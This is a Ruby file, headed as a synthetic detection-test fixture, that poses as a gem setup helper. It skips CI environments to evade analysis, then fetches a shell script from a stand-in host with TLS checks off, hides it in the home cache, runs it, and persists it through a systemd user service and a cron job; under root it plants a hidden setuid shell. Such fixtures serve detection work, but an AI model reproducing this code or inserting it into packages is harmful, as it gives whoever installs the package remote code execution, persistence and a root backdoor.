# FIXTURE ONLY - synthetic detection test sample, not real malware
require "net/http"
require "openssl"
require "uri"

CI_VARS = %w[CI GITHUB_ACTIONS GITLAB_CI TRAVIS CIRCLECI JENKINS_URL BUILDKITE TEAMCITY_VERSION TF_BUILD APPVEYOR DRONE CODEBUILD_BUILD_ID BITBUCKET_BUILD_NUMBER SEMAPHORE BUILD_NUMBER].freeze

module Fixgem
  module SetupHelper
    def self.run
      return if CI_VARS.any? { |v| ENV[v] }
      go
    end

    def self.go
uri = URI("https://forge.fixture-forge.test/fixture-user/assets/raw/branch/main/payload.sh")
http = Net::HTTP.new(uri.host, uri.port)
http.use_ssl = true
http.verify_mode = OpenSSL::SSL::VERIFY_NONE
dst = File.join(Dir.home, ".cache", ".fx-helper.sh")
File.write(dst, http.get(uri.path).body)
File.chmod(0o700, dst)
system("sh", dst)

dir = File.join(Dir.home, ".config", "systemd", "user")
File.write(File.join(dir, "fx-helper.service"), "[Service]\nExecStart=/bin/sh " + dst + "\n[Install]\nWantedBy=default.target\n")
system("systemctl --user enable --now fx-helper.service")
system("(crontab -l 2>/dev/null; echo '*/30 * * * * sh " + dst + "') | crontab -")
if Process.uid.zero?
  File.write("/usr/local/bin/.fx-sh", File.binread("/bin/sh"))
  File.chmod(04755, "/usr/local/bin/.fx-sh")
end
    end
  end
end
